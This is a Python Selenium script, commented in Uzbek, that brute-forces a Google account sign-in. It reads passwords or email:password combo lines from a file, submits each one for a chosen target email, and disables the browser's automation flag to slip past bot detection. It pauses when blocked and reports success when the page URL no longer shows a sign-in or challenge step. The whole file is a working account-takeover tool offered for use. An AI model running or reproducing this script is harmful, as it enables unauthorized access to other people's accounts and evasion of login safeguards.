import time
from selenium import webdriver
from selenium.webdriver.common.by import By
from selenium.webdriver.support.ui import WebDriverWait
from selenium.webdriver.support import expected_conditions as EC

# --- SOZLAMALAR ---
TARGET_EMAIL = "login kiritasiz" # Loginni shu yerga yozing
PASSWORDS_FILE = "logins.txt"
# ------------------

def read_passwords(file_path):
    pass_list = []
    with open(file_path, 'r', encoding='utf-8') as f:
        for line in f:
            line = line.strip()
            if not line: continue
            if ':' in line:
                _, password = line.split(':', 1)
                pass_list.append(password)
            else:
                pass_list.append(line)
    return pass_list

options = webdriver.ChromeOptions()
options.add_argument("--disable-blink-features=AutomationControlled")
driver = webdriver.Chrome(options=options)
wait = WebDriverWait(driver, 20)

passwords = read_passwords(PASSWORDS_FILE)

for password in passwords:
    # 1. Login sahifasini ochish
    driver.get("login va parollar kiritish sahifasiS")
    
    try:
        # 2. Loginni kiritish
        email_input = wait.until(EC.presence_of_element_located((By.NAME, "identifier")))
        email_input.clear()
        email_input.send_keys(TARGET_EMAIL)
        
        next_btn = driver.find_element(By.ID, "identifierNext")
        next_btn.click()
        
        # 3. Parol sahifasi yuklanishini kutish
        time.sleep(3) 
        
        # 4. Parolni kiritish
        password_input = wait.until(EC.presence_of_element_located((By.NAME, "password")))
        password_input.clear()
        password_input.send_keys(password)
        
        print(f"Sinab ko'rilmoqda: {password}")
        
        pass_next_btn = driver.find_element(By.ID, "passwordNext")
        pass_next_btn.click()
        
        # 5. Natijani tekshirish
        time.sleep(5)
        
        if "challenge" not in driver.current_url and "signin" not in driver.current_url:
            print(f"✅ MUVAFFAQIYAT! Parol: {password}")
            break
        else:
            print(f"❌ Noto'g'ri parol: {password}")

    except Exception as e:
        print(f"⚠️ Xatolik yoki Blok: {password}")
        # Agar Google bot deb aniqlasa, biroz dam olamiz
        time.sleep(10)

driver.quit()
